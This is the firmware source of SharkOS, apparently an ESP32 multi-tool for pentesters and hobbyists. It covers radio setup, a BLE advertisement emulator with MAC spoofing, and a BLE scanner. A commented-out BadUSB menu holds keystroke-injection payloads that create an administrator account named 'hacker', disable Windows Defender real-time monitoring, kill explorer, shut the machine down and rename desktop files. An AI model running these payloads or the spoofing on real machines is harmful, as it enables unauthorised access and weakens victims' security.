  Serial.println("main.setup: deviceSetup() returned");

  // Run boot-time radio test on all radios (CC1101x2, LoRa, NFC, nRF24).
  // If any radio fails, LED turns red for 3 seconds.
  bootRadioTest();

  // Ensure advertising is active so previously-paired clients can connect
  BLE.getAdvertising().start(0);  // v4: 0 = advertise indefinitely

  // Initialize BLE command/event subsystem
  events_init();

  // Initialize NoModem SDR radio arbiter & PSRAM cell buffer
  sdr_arbiter_init();

  // Load persisted TX power levels from NVS and apply safe hardware defaults
  tx_power_init();

  // Bring up the hidden WiFi control AP + TCP command server (second control
  // transport alongside BLE). Runs until a client pairs on either transport.
  wifiCtrlSetup();

  // Run full real-world boot diagnostics (CC1101 1->2 & 2->1 RF loopback,
  // LoRa, NFC, IR, ADC, Wi-Fi scan, BLE scan + emulator). Flashes yellow
  // during boot diag and continues flashing yellow until paired.
  hwDiagRunAll(true);

  // Boot time reference
  bootMillis = millis();

  // If already paired, pairingMode remains false and commands accepted
  if (paired) {
    Serial.println("Already paired (auth found)");
  }

  // Apply initial LED state
  updateStatusLed();
}

// Poll BLE characteristic (safe no-op if characteristic is null).
// This ensures commands are picked up even if a client writes without
// triggering a callback in some edge cases.
static void pollBluetoothCommands() {
  if (!pCmdChar) return;
  static String lastVal;
  String v = bleReadValue(pCmdChar);
  if (v.length() > 0 && v != lastVal) {
    lastVal = v;
    bluetooth_receive_command(v);
  }
}

// Poll USB Serial for newline-terminated PC test/diagnostic commands
static void pollSerialCommands() {
  static String serialLineBuf;
  while (Serial.available()) {
    char c = (char)Serial.read();
    if (c == '\n') {
      serialLineBuf.trim();
      if (serialLineBuf.length() > 0) {
        hwDiagHandleSerialCommand(serialLineBuf);
      }
      serialLineBuf = "";
    } else if (c != '\r') {
      if (serialLineBuf.length() < 512) serialLineBuf += c;
    }
  }
}

void loop() {
  // Accept PC serial commands (diag.run, diag.cc1101, sdr.selftest, sdr.scan, etc.)
  pollSerialCommands();

  // Pump NoModem SDR arbiter / cycle scheduler (flush results after restore)
  sdr_scan_tick();
  if (sdr_is_radio_dark()) {
    delay(50);
    return;
  }
  // If connected + paired — exit pairing mode and accept commands.
  if (paired && anyConnected && pairingMode) {
    pairingMode = false;
    Serial.println("Connected + paired — exiting pairing mode");
  }

  // Push cached boot diagnostics automatically once the Bluetooth phone
  // connects and subscribes to pStatusChar notifications (after MTU + CCCD).
  if (!anyConnected) {
    bootDiagSentThisConn = false;
    bleNotifEnabledAtMs = 0;
  } else if (!bootDiagSentThisConn && g_bootDiagDone && g_bootDiagJson.length() > 0 &&
             g_statusNotifyOn) {
    if (bleNotifEnabledAtMs == 0) {
      bleNotifEnabledAtMs = millis();
    } else if (millis() - bleNotifEnabledAtMs >= 300) {
      Serial.println("[HWDiag] Pushing cached boot diag to Bluetooth phone...");
      g_bootDiagPendingAck = false;
      notifyStatus(g_bootDiagJson.c_str());
      bootDiagSentThisConn = true;
    }
  }

  // After 5 seconds: if device has NEVER been paired, enable pairing mode so
  // the app can authenticate. If already paired (NVS), stay in silent reconnect
  // mode so a rebooted board never forces the user to re-pair.
  if (!pairingMode && !paired && (millis() - bootMillis) > 5000 &&
      g_activeTransport != XPORT_WIFI && !g_wifiClientConnected) {
    pairingMode = true;
    Serial.println("Pairing mode enabled (waiting for auth)");
    if (pStatusChar) {
      pStatusChar.setValue(String("pairing:ready"));
      pStatusChar.notify();
    }
  }

  // If connected and paired — listen for BLE commands (both callback and polling)
  if (paired && anyConnected) {
    pollBluetoothCommands();
  }

  // Pump the WiFi control transport (accept client, read command lines)
  wifiCtrlLoop();

  // Auto-restore SharkOS BLE advertising when a timed BLE blast finishes
  ble_emulate_tick();

  // Pump Flipper Zero BLE Central bridge (RX queue & auto-discovery)
  flipperBleTick();

  // Pump Coax Cable Tracer pulsed beacon (non-blocking 100ms ON/OFF)
  coaxBeaconTick();

  // Process one queued BLE event (non-blocking)
  events_process_one();

  // Handle ongoing tasks
  handleOngoingTasks();

  // Update onboard RGB LED status
  updateStatusLed();

  // Periodically log which radios are not working (every 30 seconds)
  {
    static unsigned long lastRadioLogMs = 0;
    if (millis() - lastRadioLogMs > 30000) {
      lastRadioLogMs = millis();
      // Only log CC1101 failures (required hardware).
      // LoRa/NFC/nRF24 are optional and typically not connected on this board.
      if (!radioOk_cc1101_1 || !radioOk_cc1101_2) {
        Serial.print("[RadioStatus] REQUIRED radio failure:");
        if (!radioOk_cc1101_1) Serial.print(" CC1101_1");
        if (!radioOk_cc1101_2) Serial.print(" CC1101_2");
        Serial.println();
      }
    }
  }

  // Main loop idle
  delay(200);
}


#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\bad-usb-menu.ino"
#include "globals.h"











void handlebadusbmenu() {
  // const char* menuItems[] = {
  //   "DEMO",
  //  "KEYBOARD",
  //  "HID SCRIPT",
  //  "Open Notepad",
  // "Open CMD",
  // "Show IP",
  // "Shutdown",
  // "RickRoll",
  // "Create Admin",
  // "Disable Defender",
  // "Open YouTube",
  // "Lock PC",
  // "Fake Update",
  // "Endless Notepad",
  // "Fake BSOD",
  // "Flip Screen",
  // "Matrix Effect",
  // "I'm Watching U",
  // "Open Google",
  // "Open telegram",
  // "Play Alarm Sound",
  // "Endless CMD",
  // "Type Gibberish",
  // "Spam CAPSLOCK",
  // "Open Calc",
  // "Auto 'Hacked!'",
  // "Turn Off Monitor",
  // "Open RegEdit",
  // "Kill Explorer",
  // "Flash Screen",
  // "Rename Desktop",
  // "Toggle WiFi",
  // "Auto Screenshot",
  // "Spam Emojis",
  // "Open Ctrl Panel",
  // "Troll Wallpaper",
  // "Open MS Paint",
  // "Tab Switcher"
  //   };
  // if (millis() - lastInputTime > 150) {
    

  // if (digitalRead(BTN_UP) == LOW) {
  //   selectedItem--;
  //   if (selectedItem < 0) selectedItem = menuLength - 1;
  //   scrollOffset = constrain(selectedItem - visibleItems + 1, 0, menuLength - visibleItems);
  //   lastInputTime = millis(); // ✅ حدثنا الوقت بعد الضغط
  // }

  // if (digitalRead(BTN_DOWN) == LOW) {
  //   selectedItem++;
  //   if (selectedItem >= menuLength) selectedItem = 0;
  //   scrollOffset = constrain(selectedItem - visibleItems + 1, 0, menuLength - visibleItems);
  //   lastInputTime = millis(); // ✅ حدثنا الوقت بعد الضغط
  // }

  // if (digitalRead(BTN_SELECT) == LOW) {
  //   switch (selectedItem) {

  //     case 0: //demo

  //     showRunningScreen("DEMO");
      

  // // Keyboard.press(KEY_LEFT_GUI);
  // // Keyboard.press('r');
  // // Keyboard.releaseAll();
  // // delay(1000);

  // // Keyboard.println("notepad");
  // // delay(1500);

  // delay(2000);

  // // Keyboard.println("");
  // // Keyboard.println("██╗  ██╗██╗███████╗███╗   ███╗ ██████╗ ███████╗");
  // // Keyboard.println("██║  ██║██║     ██╝████╗ ████║██╔═══██╗██╔════╝");
  // // Keyboard.println("███████║██║  ███╗  ██╔████╔██║██║   ██║███████╗");
  // // Keyboard.println("██╔══██║██║██╔══╝  ██║╚██╔╝██║██║   ██║╚════██║");
  // // Keyboard.println("██║  ██║██║███████╗██║ ╚═╝ ██║╚██████╔╝███████║");
  // // Keyboard.println("╚═╝  ╚═╝╚═╝╚══════╝╚═╝     ╚═╝ ╚═════╝ ╚══════╝");
  // // Keyboard.println("");
  // // Keyboard.println("         — CREATED BY HIKTRON —");
  // // Keyboard.println("- HIZMOS IS A FLIPPER ZERO REPLICA 'OPEN SOURCE' -");
  // // Keyboard.println("");
  // // Keyboard.println(".......... DEVELOPERS ..........");
  // // Keyboard.println("{ YOUSSEF I HIKAL && OMAR KAMEL }");
  // // Keyboard.println("");
  // // Keyboard.println("     \"\"\" MULTI TOOL DEVICE \"\"\"");
  // // Keyboard.println("");
  // // Keyboard.println("<FOR>");
  // // Keyboard.println("[*PENTESTERS & EMBED ENGINEERS*]");
  // // Keyboard.println("[*HOBBYIST , CYBER SECURITY EXPERTS*]");
  // // Keyboard.println("");
  // // Keyboard.println("#-FEATURES:");
  // // Keyboard.println("1- WIFI ATTACKS");
  // // Keyboard.println("2- BLE ATTACKS");
  // // Keyboard.println("3- BAD USB");
  // // Keyboard.println("4- NFC");
  // // Keyboard.println("5- INFRARED");
  // // Keyboard.println("6- SUB-GHZ");
  // // Keyboard.println("7- GPIO");
  // // Keyboard.println("8- APPS");
  // // Keyboard.println("9- SETTINGS");
  // // Keyboard.println("10- FILES");


      
  //     break;
  //    case 1: // keyboard
  //     runLoop(hidkeyboard);
  //     break;
  //    case 2: // saved scripts
  //    hidInit();
  //    runLoop(hidscriptmenu);
    
  //     break;


  //     case 3: // Open Notepad

  //     showRunningScreen("notepad");
  //     runCommand("notepad");
  //     break;
  //   case 4: // Open CMD
  //      showRunningScreen("opening cmd");
  //     runCommand("cmd");
  //     break;
  //   case 5: // Show IP
  //     showRunningScreen("Getting IP");
  //     runCommand("cmd");
  //     delay(500);
  //     Keyboard.print("ipconfig");
  //     Keyboard.write(KEY_RETURN);
  //     break;
  //   case 6: // Shutdown
  //   showRunningScreen("shutdown");
  //     runCommand("shutdown /s /t 0");
  //     break;
  //   case 7: // RickRoll
  //   showRunningScreen("rickroll");
  //     runCommand("cmd");
  //     delay(500);
  //     Keyboard.print("start https://www.youtube.com/watch?v=dQw4w9WgXcQ");
  //     Keyboard.write(KEY_RETURN);
  //     break;
  //   case 8: // Create Admin User
  //   showRunningScreen("create admin user");
  //     runCommand("cmd");
  //     delay(500);
  //     Keyboard.print("net user hacker 1234 /add");
  //     Keyboard.write(KEY_RETURN);
  //     delay(300);
  //     Keyboard.print("net localgroup administrators hacker /add");
  //     Keyboard.write(KEY_RETURN);
  //     break;
  //   case 9: // Disable Windows Defender
  //   showRunningScreen("disable windoes defender");
  //     runCommand("powershell");
  //     delay(500);
  //     Keyboard.print("Set-MpPreference -DisableRealtimeMonitoring $true");
  //     Keyboard.write(KEY_RETURN);
  //     break;
  //   case 10: // Open YouTube
  //   showRunningScreen("youtube");
  //     runCommand("cmd");
  //     delay(500);
  //     Keyboard.print("start https://www.youtube.com");
  //     Keyboard.write(KEY_RETURN);
  //     break;
  //   case 11: // Lock PC
  //   showRunningScreen("lock pc");
  //     runCommand("rundll32.exe user32.dll,LockWorkStation");
  //     break;
  //   case 12: // Fake Update
  //   showRunningScreen("fake update");
  //     runCommand("cmd");
  //     delay(500);
  //     Keyboard.print("start https://fakeupdate.net/win10u/");
  //     Keyboard.write(KEY_RETURN);
  //     break;

  //         case 13: // Endless Notepad
  //         showRunningScreen("endless notepad");
  //     for (int i = 0; i < 10; i++) {
  //       runCommand("notepad");
  //       delay(500);
  //     }
  //     break;

  //   case 14: // Fake BSOD (opens fullscreen image)
  //   showRunningScreen(" fake bsod");
  //     runCommand("cmd");
  //     delay(500);
  //     Keyboard.print("start https://fakeupdate.net/bsod/");
  //     Keyboard.write(KEY_RETURN);
  //     break;

  //   case 15: // Flip screen
  //   showRunningScreen("Flip screen");
  //     Keyboard.press(KEY_LEFT_CTRL);
  //     Keyboard.press(KEY_LEFT_ALT);
  //     Keyboard.press(KEY_DOWN_ARROW);
  //     delay(100);
  //     Keyboard.releaseAll();
  //     break;

  //   case 16: // Matrix effect
  //   showRunningScreen("Matrix effect");
  //     runCommand("cmd");
  //     delay(500);
  //     Keyboard.print("color 0A");
  //     Keyboard.write(KEY_RETURN);
  //     Keyboard.print(":a");
  //     Keyboard.write(KEY_RETURN);
  //     Keyboard.print("echo %random%%random%%random%%random%");
  //     Keyboard.write(KEY_RETURN);
  //     Keyboard.print("goto a");
  //     Keyboard.write(KEY_RETURN);
  //     break;

  //   case 17: // I'm watching you prank
  //   showRunningScreen(" iam watching you");
  //     for (int i = 0; i < 5; i++) {
  //       runCommand("notepad");
  //       delay(1000);
  //       Keyboard.print("I'm watching you...");
  //       delay(5000);
  //     }
  //     break;

  //         case 18: // Open Google
  //         showRunningScreen("open google");
  //     runCommand("cmd");
  //     delay(500);
  //     Keyboard.print("start https://www.google.com");
  //     Keyboard.write(KEY_RETURN);
  //     break;

  //   case 19: // Open telegram
  //   showRunningScreen("open telegram");
  //     runCommand("cmd");
  //     delay(500);
  //     Keyboard.print("start https://web.telegram.org/");
  //     Keyboard.write(KEY_RETURN);
  //     break;

  //   case 20: // Alarm Sound
  //   showRunningScreen("alarm sound");
  //     runCommand("cmd");
  //     delay(500);
  //     Keyboard.print("start https://www.soundjay.com/button/beep-07.wav");
  //     Keyboard.write(KEY_RETURN);
  //     break;

  //   case 21: // Endless CMD
  //   showRunningScreen("endless smd");
  //     for (int i = 0; i < 20; i++) {
  //       runCommand("cmd");
  //       delay(300);
  //     }
  //     break;

  //   case 22: // Gibberish
  //   showRunningScreen("gibberish");
  //     for (int i = 0; i < 100; i++) {
  //       char c = random(33, 127);
  //       Keyboard.write(c);
  //       delay(50);
  //     }
  //     break;

  //   case 23: // CAPSLOCK Spam
  //   showRunningScreen("caps lock spam");
  //     for (int i = 0; i < 10; i++) {
  //       Keyboard.press(KEY_CAPS_LOCK);
  //       delay(200);
  //       Keyboard.release(KEY_CAPS_LOCK);
  //       delay(200);
  //     }
  //     break;

  //   case 24: // Calculator
  //   showRunningScreen("claculator");
  //     runCommand("calc");
  //     break;

  //   case 25: // Auto Type "Hacked!"
  //   showRunningScreen("hacked");
  //     for (int i = 0; i < 5; i++) {
  //       Keyboard.print("Hacked!");
  //       Keyboard.write(KEY_RETURN);
  //       delay(1000);
  //     }
  //     break;

  //   case 26: // Turn off monitor (Windows only)
  //   showRunningScreen("turn off monitor");
  //     runCommand("powershell");
  //     delay(500);
  //     Keyboard.print("(Add-Type '[DllImport(\"user32.dll\")]public static extern int SendMessage(int hWnd, int hMsg, int wParam, int lParam);' -Name a -Pas)::SendMessage(-1,0x0112,0xF170,2)");
  //     Keyboard.write(KEY_RETURN);
  //     break;

  //   case 27: // RegEdit
  //   showRunningScreen("regedit");
  //     runCommand("regedit");
  //     break;

  //   case 28: // Kill Explorer
  //   showRunningScreen(" kill explorer");
  //     runCommand("taskkill /f /im explorer.exe");
  //     break;

  //   case 29: // Flash screen (by changing background rapidly)
  //   showRunningScreen(" flash screen");
  //     for (int i = 0; i < 10; i++) {
  //       runCommand("color 4F");
  //       delay(200);
  //       runCommand("color 1F");
  //       delay(200);
  //     }
  //     break;

  //   case 30: // Rename Desktop Files (basic prank)

  //   showRunningScreen("rename desktop files");
  //     runCommand("powershell");
  //     delay(500);
  //     Keyboard.print("Get-ChildItem \"$env:USERPROFILE\\Desktop\" | Rename-Item -NewName {'hacked'+$_.Name}");
  //     Keyboard.write(KEY_RETURN);
  //     break;

  //   case 31: // Toggle WiFi (requires admin)
  //   showRunningScreen("toggle wifi");
  //     runCommand("cmd");
  //     delay(500);
  //     Keyboard.print("netsh interface set interface Wi-Fi disabled");
  //     Keyboard.write(KEY_RETURN);
  //     delay(1000);
  //     Keyboard.print("netsh interface set interface Wi-Fi enabled");
  //     Keyboard.write(KEY_RETURN);
  //     break;

  //   case 32: // Screenshot
  //   showRunningScreen("screenshot");
  // runCommand("powershell");
  // delay(500);
  // Keyboard.print("Add-Type -AssemblyName System.Windows.Forms;");
  // Keyboard.write(KEY_RETURN);
  // delay(300);
  // Keyboard.print("[System.Windows.Forms.SendKeys]::SendWait('%{PRTSC}')");
  // Keyboard.write(KEY_RETURN);
  // break;


  //   case 33: // Emoji spam
  //   showRunningScreen("emoji spam");
  //     for (int i = 0; i < 10; i++) {
  //       Keyboard.print("😂💀🔥");
  //       Keyboard.write(KEY_RETURN);
  //       delay(500);
  //     }
  //     break;

  //   case 34: // Control Panel
  //   showRunningScreen("control panel");
  //     runCommand("control");
  //     break;

  //   case 35: // Troll wallpaper
  //   showRunningScreen("troll wallpaper");
  //     runCommand("cmd");
  //     delay(500);
  //     Keyboard.print("start https://i.imgur.com/trollface.png");
  //     Keyboard.write(KEY_RETURN);
  //     break;

  //   case 36: // MS Paint
  //   showRunningScreen("ms paint");
  //     runCommand("mspaint");
  //     break;

  //   case 37: // Auto Tab Switcher
  //   showRunningScreen(" auto tab switcher");
  //     for (int i = 0; i < 10; i++) {
  //       Keyboard.press(KEY_LEFT_CTRL);
  //       Keyboard.press(KEY_TAB);
  //       delay(100);
  //       Keyboard.releaseAll();
  //       delay(300);
  //     }
  //     break;
  //   }
  //   lastInputTime = millis(); // ✅ حدثنا الوقت بعد الضغط
  // }
  // }

  
}







// void runCommand(const char* command) {
//   Keyboard.press(KEY_LEFT_GUI);
//   Keyboard.press('r');
//   delay(100);
//   Keyboard.releaseAll();
//   delay(300);
//   Keyboard.print(command);
//   Keyboard.write(KEY_RETURN);
// }






#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\ble-emulator.ino"
// ─────────────────────────────────────────────────────────────────────────
// BLE emulator / connectionless advertisement blaster (arduino-esp32 v4 BLE)
//
// Makes the ESP32 advertise ("emulate") a target BLE device so a nearby
// central believes it has found that device. Triggered over the SharkOS BLE
// or Wi-Fi control link by `ble.emulate.start` / `ble.blast` / `ble.emulate.stop`.
//
// What it does:
//   - Rewrites the outgoing advertisement using the v4 BLEAdvertising /
//     BLEAdvertisementData value-handle API (name, optional 16/32/128-bit
//     service UUID, manufacturer-specific data, or raw AD payload via raw_hex).
//   - Optionally (spoof_mac:true) switches to a static-random address
//     (top two bits forced to 0xC0 per BT Core Spec) via BLE.setOwnAddress /
//     BLE.setOwnAddressType(BTAddress::Type::Random).
//   - Optionally boosts TX power to +9 dBm (max_power:true) and restores the
//     previous power level on stop.
//   - Supports bounded connectionless bursts via duration_ms / goes, stopped
//     automatically from ble_emulate_tick().
//   - ble_emulate_stop() restores the public address type, saved TX power,
//     and normal "SharkOS" service advertisement without dropping GATT.
// ─────────────────────────────────────────────────────────────────────────
#include "globals.h"
#include <BLE.h>
#include <vector>

// SharkOS primary service UUID (kept in sync with BLE_SERVICE_UUID in
// hardware-utils.ino). Declared locally so this file does not depend on
// sketch concatenation order.
static const char *kSharkosServiceUuid = "4fafc201-1fbd-459e-8fcc-c5c9c331914b";

// Runtime emulator state (visible via globals.h extern).
bool   g_bleEmulating = false;
String g_bleEmulateName = String();

static bool     g_bleMacSpoofed = false;
static bool     g_blePowerBoosted = false;
static int8_t   g_bleSavedPowerDbm = 0;
static uint32_t g_bleStopAtMs = 0;

static void ble_emulate_hex_to_bytes(const String &hex, std::vector<uint8_t> &out) {
  out.clear();
  int hi = -1;
  for (size_t i = 0; i < hex.length(); ++i) {
    char c = hex.charAt(i);
    int v;
    if (c >= '0' && c <= '9') v = c - '0';
    else if (c >= 'a' && c <= 'f') v = 10 + (c - 'a');
    else if (c >= 'A' && c <= 'F') v = 10 + (c - 'A');
    else continue; // skip separators (':', '-', spaces)
    if (hi < 0) {
      hi = v;
    } else {
      out.push_back((uint8_t)((hi << 4) | v));
      hi = -1;
    }
  }
}

// Parse "AA:BB:CC:DD:EE:FF" (or "aabbccddeeff") into a NimBLE little-endian
// address array (out[0] = LSB, out[5] = MSB).
static bool ble_emulate_parse_mac(const String &macStr, uint8_t out[6]) {
  std::vector<uint8_t> bytes;
  ble_emulate_hex_to_bytes(macStr, bytes);
  if (bytes.size() != 6) return false;
  for (int i = 0; i < 6; ++i) out[i] = bytes[5 - i];
  return true;
}

static String ble_emulate_format_mac(const uint8_t addr[6]) {
  char buf[18];
  snprintf(buf, sizeof(buf), "%02X:%02X:%02X:%02X:%02X:%02X",
           addr[5], addr[4], addr[3], addr[2], addr[1], addr[0]);
  return String(buf);
}

static void ble_emulate_restore_sharkos_adv(BLEAdvertising &adv) {
  adv.reset();
  adv.setType(BLEAdvType::ConnectableScannable);
  adv.setInterval(100, 160);

  BLEAdvertisementData restore;
  restore.setFlags(BLEAdvFlag::GeneralDisc | BLEAdvFlag::BrEdrNotSupported);
  restore.setName("SharkOS");
  restore.addServiceUUID(BLEUUID(kSharkosServiceUuid));
  adv.setAdvertisementData(restore);
  adv.setScanResponse(true);
  adv.start(0);
}

String ble_emulate_start(const String &name,
                         const String &serviceUuid,
                         const String &manufacturerHex,
                         const String &macStr,
                         bool spoofMac,
                         const String &rawHex,
                         uint32_t durationMs,
                         uint16_t goes,
                         bool maxPower = false) {
  BLEAdvertising adv = BLE.getAdvertising();
  if (!adv) {
    g_bleEmulating = false;
    return String("{\"ble_emulate\":{\"active\":false,\"error\":\"no_advertising\"}}");
  }

  adv.stop();
  adv.reset();

  // Restore any prior spoof/power overrides cleanly before reconfiguring.
  if (g_bleMacSpoofed) {
    BLE.setOwnAddressType(BTAddress::Type::Public);
    g_bleMacSpoofed = false;
  }
  if (g_blePowerBoosted) {
    BLE.setPower(g_bleSavedPowerDbm);
    g_blePowerBoosted = false;
  }

  String advName = name.length() ? name : String("BLE-Device");
  std::vector<uint8_t> rawBytes;
  if (rawHex.length() >= 2) {
    ble_emulate_hex_to_bytes(rawHex, rawBytes);
    if (rawBytes.size() > BLEAdvertisementData::LEGACY_MAX_PAYLOAD) {
      rawBytes.resize(BLEAdvertisementData::LEGACY_MAX_PAYLOAD);
    }
  }

  std::vector<uint8_t> mfgBytes;
  if (manufacturerHex.length() >= 2) {
    ble_emulate_hex_to_bytes(manufacturerHex, mfgBytes);
  }

  BLEAdvertisementData advData;
  BLEAdvertisementData scanData;

  if (!rawBytes.empty()) {
    advData.addRaw(rawBytes.data(), rawBytes.size());
    if (name.length()) {
      scanData.setName(advName);
    }
  } else {
    advData.setFlags(BLEAdvFlag::GeneralDisc | BLEAdvFlag::BrEdrNotSupported);
    advData.setName(advName);
    if (serviceUuid.length()) {
      advData.addServiceUUID(BLEUUID(serviceUuid.c_str()));
    }
    if (mfgBytes.size() >= 2) {
      uint16_t companyId = (uint16_t)mfgBytes[0] | ((uint16_t)mfgBytes[1] << 8);
      const uint8_t *payload = (mfgBytes.size() > 2) ? (mfgBytes.data() + 2) : nullptr;
      advData.setManufacturerData(companyId, payload, mfgBytes.size() - 2);
    } else if (mfgBytes.size() == 1) {
      uint8_t oneField[3] = { 2, 0xFF, mfgBytes[0] };
      advData.addRaw(oneField, sizeof(oneField));
    }
    // Keep service UUID discoverable via scan response when adv payload is tight.
    if (serviceUuid.length() && advData.length() >= 28) {
      scanData.addServiceUUID(BLEUUID(serviceUuid.c_str()));
    }
  }

  bool isBlast = (!rawBytes.empty() && (goes > 0 || durationMs > 0));
  BLEAdvType chosenType = isBlast ? BLEAdvType::NonConnectable : BLEAdvType::ConnectableScannable;
  adv.setType(chosenType);
  if (isBlast) {
    adv.setInterval(20, 40);
  } else {
    adv.setInterval(100, 160);
  }

  adv.setAdvertisementData(advData);
  if (scanData.length() > 0) {
    adv.setScanResponse(true);
    adv.setScanResponseData(scanData);
  } else {
    adv.setScanResponse(false);
  }

  if (maxPower) {
    g_bleSavedPowerDbm = BLE.getPower();
    BLE.setPower(9);
    g_blePowerBoosted = true;
  }

  bool macSpoofed = false;
  String effectiveMac;
  if (spoofMac && macStr.length()) {
    uint8_t addr[6];
    if (ble_emulate_parse_mac(macStr, addr)) {
      // Static random address requires the two MSBs set (addr[5] is MSB in NimBLE LE).
      addr[5] |= 0xC0;
      BTAddress rndAddr(addr, BTAddress::Type::Random);
      if (BLE.setOwnAddress(rndAddr) == BTStatus::OK &&
          BLE.setOwnAddressType(BTAddress::Type::Random) == BTStatus::OK) {
        macSpoofed = true;
        g_bleMacSpoofed = true;
        effectiveMac = ble_emulate_format_mac(addr);
      } else {
        Serial.println("[BLEEmulate] setOwnAddress/setOwnAddressType failed — keeping factory address");
      }
    } else {
      Serial.println("[BLEEmulate] could not parse mac param");
    }
  }

  BTStatus st = adv.start(0);
  // When CONFIG_BT_NIMBLE_MAX_CONNECTIONS=1 and a GATT control client is already
  // connected, NimBLE rejects ConnectableScannable with BLE_HS_ENOMEM (rc=6).
  // Fall back to ScannableUndirected (then NonConnectable) so emulation works
  // live over-the-air without dropping the phone's control link.
  if (st != BTStatus::OK && chosenType == BLEAdvType::ConnectableScannable) {
    chosenType = BLEAdvType::ScannableUndirected;
    adv.setType(chosenType);
    st = adv.start(0);
    if (st != BTStatus::OK) {
      chosenType = BLEAdvType::NonConnectable;
      adv.setType(chosenType);
      st = adv.start(0);
    }
  }
  if (st != BTStatus::OK) {
    int errCode = static_cast<int>(st);
    Serial.printf("[BLEEmulate] adv.start(0) failed (status=%d)\n", errCode);
    if (g_bleMacSpoofed) {
      BLE.setOwnAddressType(BTAddress::Type::Public);
      g_bleMacSpoofed = false;
    }
    if (g_blePowerBoosted) {
      BLE.setPower(g_bleSavedPowerDbm);
      g_blePowerBoosted = false;
    }
    ble_emulate_restore_sharkos_adv(adv);
    g_bleEmulating = false;
    g_bleEmulateName = String();
    g_bleStopAtMs = 0;

    String errResp = "{\"ble_emulate\":{\"active\":false,\"error\":\"adv_start_failed\",\"status\":";
    errResp += errCode;
    errResp += "}}";
    return errResp;
  }

  if (durationMs > 0) {
    g_bleStopAtMs = millis() + durationMs;
  } else if (goes > 0) {
    g_bleStopAtMs = millis() + (uint32_t)goes * 250UL;
  } else {
    g_bleStopAtMs = 0;
  }

  g_bleEmulating = true;
  g_bleEmulateName = advName;
  Serial.printf("[BLEEmulate] advertising as '%s' (svc=%s, manuf=%s, raw=%uB, mac_spoofed=%s%s%s, max_pwr=%d, dur=%lu)\n",
                advName.c_str(),
                serviceUuid.length() ? serviceUuid.c_str() : "-",
                manufacturerHex.length() ? manufacturerHex.c_str() : "-",
                (unsigned)rawBytes.size(),
                macSpoofed ? "yes " : "no",
                macSpoofed ? "as " : "",
                macSpoofed ? effectiveMac.c_str() : "",
                maxPower ? 1 : 0,
                (unsigned long)durationMs);

  String resp = "{\"ble_emulate\":{\"active\":true,\"name\":\"";
  resp += advName;
  resp += "\",\"mac_spoofed\":";
  resp += macSpoofed ? "true" : "false";
  if (macSpoofed) {
    resp += ",\"mac\":\"";
    resp += effectiveMac;
    resp += "\"";
  }
  if (maxPower) {
    resp += ",\"max_power\":true";
  }
  if (durationMs > 0) {
    resp += ",\"duration_ms\":";
    resp += durationMs;
  }
  if (goes > 0) {
    resp += ",\"goes\":";
    resp += goes;
  }
  if (!rawBytes.empty()) {
    resp += ",\"raw_len\":";
    resp += (unsigned)rawBytes.size();
  }
  resp += "}}";
  return resp;
}

String ble_emulate_stop() {
  BLEAdvertising adv = BLE.getAdvertising();
  if (adv) {
    adv.stop();
    if (g_bleMacSpoofed) {
      if (BLE.setOwnAddressType(BTAddress::Type::Public) != BTStatus::OK) {
        Serial.println("[BLEEmulate] could not restore public address type");
      }
      g_bleMacSpoofed = false;
    }
    if (g_blePowerBoosted) {
      BLE.setPower(g_bleSavedPowerDbm);
      g_blePowerBoosted = false;
    }
    ble_emulate_restore_sharkos_adv(adv);
    Serial.println("[BLEEmulate] stopped — restored SharkOS advertisement");
  }

  g_bleEmulating = false;
  g_bleEmulateName = String();
  g_bleStopAtMs = 0;
  return String("{\"ble_emulate\":{\"active\":false,\"restored\":true}}");
}

void ble_emulate_tick() {
  if (g_bleEmulating && g_bleStopAtMs != 0 && (int32_t)(millis() - g_bleStopAtMs) >= 0) {
    ble_emulate_stop();
  }
}

#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\ble-scanner.ino"
#include "globals.h"

int g_bleRssiThreshold = -100;

static String bytesToUpperHex(const uint8_t *buf, size_t len) {
  if (!buf || len == 0) return "";
  String out;
  out.reserve(len * 2);
  const char hex[] = "0123456789ABCDEF";
  for (size_t i = 0; i < len; i++) {
    out += hex[(buf[i] >> 4) & 0x0F];
    out += hex[buf[i] & 0x0F];
  }
  return out;
}

// v4.0: scan results arrive via a lambda registered with scan.onResult(), not an
// abstract-class callback. This free function is registered in blescanner_ensure_init().
static void blescanner_onResult(BLEAdvertisedDevice advertisedDevice) {
  {
    int rssi = advertisedDevice.getRSSI();
    if (rssi < g_bleRssiThreshold) return;

    String addr = advertisedDevice.getAddress().toString();
    const uint8_t *rawPtr = advertisedDevice.getPayload();
    size_t rawLen   = advertisedDevice.getPayloadLength();
    if (rawLen > 62) rawLen = 62;
    String rawHex = bytesToUpperHex(rawPtr, rawLen);

    // Deduplicate by (address + exact raw AD payload) so pressing multiple buttons
    // on the SAME connectionless BLE fan remote records each distinct blast!
    for (size_t i = 0; i < blescanner_devices.size(); i++) {
      if (blescanner_devices[i].address == addr && blescanner_devices[i].rawHex == rawHex) {
        blescanner_devices[i].rssi = advertisedDevice.getRSSI();
        if (advertisedDevice.haveName() && blescanner_devices[i].name == "(no name)") {
          blescanner_devices[i].name = advertisedDevice.getName();
        }
        return;
      }
    }
    if (blescanner_devices.size() >= 36) return;

    blescanner_Device dev;
    dev.name = advertisedDevice.getName();
    if (dev.name.length() == 0) dev.name = "(no name)";
    dev.address = addr;
    dev.rssi = advertisedDevice.getRSSI();
    dev.rawHex = rawHex;
    dev.addrType = advertisedDevice.getAddressType();

    if (advertisedDevice.haveManufacturerData()) {
      String mData = advertisedDevice.getManufacturerDataString();
      dev.manufacturer = bytesToUpperHex((const uint8_t *)mData.c_str(), mData.length());
    } else {
      dev.manufacturer = "";
    }

    if (advertisedDevice.haveServiceUUID()) {
      dev.deviceType = advertisedDevice.getServiceUUID().toString();
    } else {
      dev.deviceType = "";
    }

    blescanner_devices.push_back(dev);
  }
};

// void blescanner_scan() {
//   blescanner_devices.clear();
//   // CRITICAL: Do NOT call BLEDevice::init("") here!
//   // It re-initializes the entire BLE stack, destroying the GATT server
//   // ("SharkOS") and killing any active BLE connections. The BLE stack
//   // is already initialized in deviceSetup().
//   blescanner_pBLEScan = BLEDevice::getScan();
//   blescanner_pBLEScan->setAdvertisedDeviceCallbacks(new blescanner_AdvertisedDeviceCallbacks(), false);
//   blescanner_pBLEScan->setActiveScan(false); // passive scan to reduce interference with GATT
